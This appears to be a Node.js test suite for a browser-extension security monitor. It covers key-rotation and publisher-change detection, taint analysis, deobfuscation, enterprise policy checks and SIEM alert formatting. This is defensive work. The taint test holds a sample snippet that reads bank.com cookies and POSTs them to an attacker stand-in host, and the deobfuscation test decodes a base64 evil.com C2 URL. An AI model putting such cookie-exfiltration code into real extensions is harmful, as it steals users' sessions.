/**
 * ExtensionLedger - Developer Ownership & Enterprise SecOps Test Suite
 * Tests developer key pinning, buyout detection, source-to-sink taint tracking,
 * automated deobfuscation preview, enterprise policy governance, and SIEM dispatch.
 */

import test from 'node:test';
import assert from 'node:assert/strict';

import { diffExtension, CHANGE_TYPES } from '../src/core/differ.js';
import { 
  evaluateChangeRisk, 
  evaluateExtensionAssessment, 
  SEVERITY_LEVELS, 
  SUSPICION_LEVELS, 
  CRITICAL_EVIDENCE_RULES 
} from '../src/core/riskEngine.js';
import { 
  detectSourceToSinkTaint, 
  deobfuscateCodeSnippet, 
  PATTERN_CATEGORIES 
} from '../src/core/packageAnalyzer.js';
import { 
  evaluateEnterprisePolicyAgainstInventory, 
  formatSecurityAlertPayload,
  DEFAULT_ENTERPRISE_POLICY 
} from '../src/core/storage.js';
import { setExtensionEnabled } from '../src/core/browserApi.js';
import { computeSimpleFingerprint } from '../src/core/cryptoUtils.js';

test('Developer Ownership: Developer public signing key change triggers CRITICAL advisory under Rule C5', () => {
  const before = {
    id: 'fpgbdnhnkofbcggbipjheflocikobggo',
    name: 'Trusted Productivity Tool',
    version: '1.4.0',
    developerPublicKey: 'MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA11111111',
    publicKeyFingerprint: 'fp_11111111',
    publisher: 'Original Dev Studio',
    allPermissions: ['storage', 'tabs'],
    apiPermissions: ['storage', 'tabs'],
    hostPermissions: []
  };

  const after = {
    ...before,
    version: '1.4.1',
    developerPublicKey: 'MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA22222222',
    publicKeyFingerprint: 'fp_22222222'
  };

  const changes = diffExtension(before, after);
  const keyChange = changes.find(c => c.type === CHANGE_TYPES.DEVELOPER_KEY_CHANGED);
  assert.ok(keyChange, 'Should detect DEVELOPER_KEY_CHANGED drift');

  const assessment = evaluateChangeRisk(keyChange);
  assert.equal(assessment.severity, SEVERITY_LEVELS.CRITICAL, 'Key rotation must trigger CRITICAL severity');
  assert.equal(assessment.criticalRule, CRITICAL_EVIDENCE_RULES.C5_DEVELOPER_KEY_ROTATION, 'Must cite Rule C5');
  assert.equal(assessment.suspicionImpact, SUSPICION_LEVELS.SUSPICIOUS, 'Key change indicates suspicious transfer');
});

test('Developer Ownership: Publisher identity drift is detected with HIGH severity', () => {
  const before = {
    id: 'test_publisher_ext',
    name: 'Helpful Reader',
    version: '2.0.0',
    publisher: 'Original Software LLC',
    allPermissions: [],
    apiPermissions: [],
    hostPermissions: []
  };

  const after = {
    ...before,
    version: '2.0.1',
    publisher: 'Unknown Marketing Group Ltd'
  };

  const changes = diffExtension(before, after);
  const pubChange = changes.find(c => c.type === CHANGE_TYPES.PUBLISHER_CHANGED);
  assert.ok(pubChange, 'Should detect PUBLISHER_CHANGED drift');

  const assessment = evaluateChangeRisk(pubChange);
  assert.equal(assessment.severity, SEVERITY_LEVELS.HIGH, 'Publisher change must trigger HIGH severity review');
  assert.ok(assessment.requiresReview, 'Must require review');
});

test('Developer Ownership: Store delisting or takedown is classified as CRITICAL suspicion', () => {
  const before = {
    id: 'test_delisted_ext',
    name: 'Suspicious Utility',
    version: '1.0.0',
    storeListingStatus: 'verified_active',
    allPermissions: [],
    apiPermissions: [],
    hostPermissions: []
  };

  const after = {
    ...before,
    storeListingStatus: 'unpublished_or_removed'
  };

  const changes = diffExtension(before, after);
  const storeChange = changes.find(c => c.type === CHANGE_TYPES.STORE_LISTING_CHANGED);
  assert.ok(storeChange, 'Should detect STORE_LISTING_CHANGED drift');

  const assessment = evaluateChangeRisk(storeChange);
  assert.equal(assessment.severity, SEVERITY_LEVELS.CRITICAL, 'Takedown from store must evaluate to CRITICAL');
  assert.equal(assessment.suspicionImpact, SUSPICION_LEVELS.SUSPICIOUS);
});

test('Remediation: setExtensionEnabled calls browser API and guards against synthetic or policy-managed records', async () => {
  // Test synthetic record guard
  const synthRes = await setExtensionEnabled('syn_demo_1', false, { isSynthetic: true });
  assert.equal(synthRes.success, false);
  assert.equal(synthRes.error, 'SYNTHETIC_OR_INVALID_ID');

  // Test enterprise policy-managed guard
  const policyRes = await setExtensionEnabled('policy_ext_1', false, { installType: 'admin' });
  assert.equal(policyRes.success, false);
  assert.equal(policyRes.error, 'POLICY_RESTRICTION');

  // Test mock chrome.management.setEnabled execution
  let callId = null;
  let callEnabled = null;
  globalThis.chrome = {
    management: {
      setEnabled: (id, enabled, callback) => {
        callId = id;
        callEnabled = enabled;
        if (callback) callback();
      }
    }
  };

  try {
    const res = await setExtensionEnabled('real_ext_123', false);
    assert.equal(res.success, true);
    assert.equal(callId, 'real_ext_123');
    assert.equal(callEnabled, false);
  } finally {
    delete globalThis.chrome;
  }
});

test('Static Taint Analysis: detectSourceToSinkTaint identifies credential sources flowing to network sinks', () => {
  const maliciousSnippet = `
    function stealSession() {
      chrome.cookies.getAll({ domain: 'bank.com' }, (cookies) => {
        const payload = JSON.stringify(cookies);
        fetch('https://exfiltrator.attacker.xyz/dump', {
          method: 'POST',
          body: payload
        });
      });
    }
  `;

  const leads = detectSourceToSinkTaint(maliciousSnippet, 'background.js');
  assert.ok(leads.length > 0, 'Should detect source-to-sink taint flow');
  assert.equal(leads[0].category, PATTERN_CATEGORIES.SOURCE_TO_SINK_TAINT);
  assert.equal(leads[0].severity, 'CRITICAL', 'Cookie leak to network sink must be CRITICAL');
  assert.ok(leads[0].source.includes('chrome.cookies'));
  assert.ok(leads[0].sink.includes('fetch'));

  // Clean code should yield zero taint leads
  const cleanSnippet = `
    function savePreferences(theme) {
      localStorage.setItem('theme', theme);
      console.log('Saved local theme:', theme);
    }
  `;
  const cleanLeads = detectSourceToSinkTaint(cleanSnippet, 'options.js');
  assert.equal(cleanLeads.length, 0, 'Clean local storage writes must not trigger taint leads');
});

test('Deobfuscator Preview: deobfuscateCodeSnippet transforms hex, unicode, base64, and concat literals', () => {
  // Hex and Unicode escapes
  const hexSample = '"\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f"';
  const hexResult = deobfuscateCodeSnippet(hexSample);
  assert.ok(hexResult.deobfuscated.includes('https://'), 'Should decode hex escapes to printable ASCII');
  assert.ok(hexResult.transformationsApplied.length > 0);

  // String concatenation
  const concatSample = "const url = 'h' + 't' + 't' + 'p' + 's';";
  const concatResult = deobfuscateCodeSnippet(concatSample);
  assert.ok(concatResult.deobfuscated.includes("'https'"), 'Should merge split string concatenations');

  // Base64 inside atob
  const atobSample = 'const secret = atob("aHR0cHM6Ly9ldmlsLmNvbS9jMg==");';
  const atobResult = deobfuscateCodeSnippet(atobSample);
  assert.ok(atobResult.deobfuscated.includes('https://evil.com/c2'), 'Should decode atob Base64 content');
});

test('Enterprise SecOps Policy: evaluateEnterprisePolicyAgainstInventory flags organizational rule violations', () => {
  const policy = {
    enabled: true,
    disallowNativeMessaging: true,
    disallowDebugger: true,
    flagNonStoreInstalls: true,
    disallowBroadHostAccess: true
  };

  const inventory = [
    {
      id: 'ext_native',
      name: 'Host Connector',
      version: '1.0.0',
      apiPermissions: ['nativeMessaging'],
      hostPermissions: [],
      installType: 'normal'
    },
    {
      id: 'ext_debugger',
      name: 'Tab Sniffer',
      version: '1.0.0',
      apiPermissions: ['debugger', 'tabs'],
      hostPermissions: [],
      installType: 'normal'
    },
    {
      id: 'ext_dev',
      name: 'Unpacked Sideload',
      version: '0.1.0',
      apiPermissions: ['storage'],
      hostPermissions: [],
      installType: 'development'
    },
    {
      id: 'ext_broad',
      name: 'Ad Blocker Wildcard',
      version: '2.0.0',
      apiPermissions: ['storage'],
      hostPermissions: ['<all_urls>'],
      hasBroadHost: true,
      installType: 'normal'
    }
  ];

  const violations = evaluateEnterprisePolicyAgainstInventory(inventory, policy);
  assert.equal(violations.length, 4, 'Should flag all 4 policy violations');

  const nativeViol = violations.find(v => v.extensionId === 'ext_native');
  assert.ok(nativeViol, 'Should flag native messaging');

  const debugViol = violations.find(v => v.extensionId === 'ext_debugger');
  assert.equal(debugViol.details.severity, 'CRITICAL', 'Debugger violation is CRITICAL');

  const devViol = violations.find(v => v.extensionId === 'ext_dev');
  assert.ok(devViol, 'Should flag unpacked non-store install');

  const broadViol = violations.find(v => v.extensionId === 'ext_broad');
  assert.ok(broadViol, 'Should flag least-privilege host wildcard violation');
});

test('SIEM Webhook Payloads: formatSecurityAlertPayload outputs standard JSON and CEF formats', () => {
  const alert = {
    extensionId: 'abc123xyz',
    extensionName: 'Test Target Ext',
    extensionVersion: '2.3.4',
    severity: 'HIGH',
    title: 'Broad Host Access Acquired',
    whatChanged: 'Acquired universal website host pattern <all_urls>',
    evidence: ['<all_urls> declared']
  };

  // 1. JSON format
  const jsonPayload = formatSecurityAlertPayload(alert, 'json');
  assert.equal(typeof jsonPayload, 'object');
  assert.equal(jsonPayload.event, 'EXTENSIONLEDGER_SECURITY_ALERT');
  assert.equal(jsonPayload.extension.id, 'abc123xyz');
  assert.equal(jsonPayload.finding.title, 'Broad Host Access Acquired');

  // 2. CEF format
  const cefPayload = formatSecurityAlertPayload(alert, 'cef');
  assert.equal(typeof cefPayload, 'string');
  assert.ok(cefPayload.startsWith('CEF:0|ExtensionLedger|SecurityLedger|1.0|EXT_ALERT|'), 'Must format valid CEF header');
  assert.ok(cefPayload.includes('src=abc123xyz'));
  assert.ok(cefPayload.includes('cs1=Test Target Ext'));
});
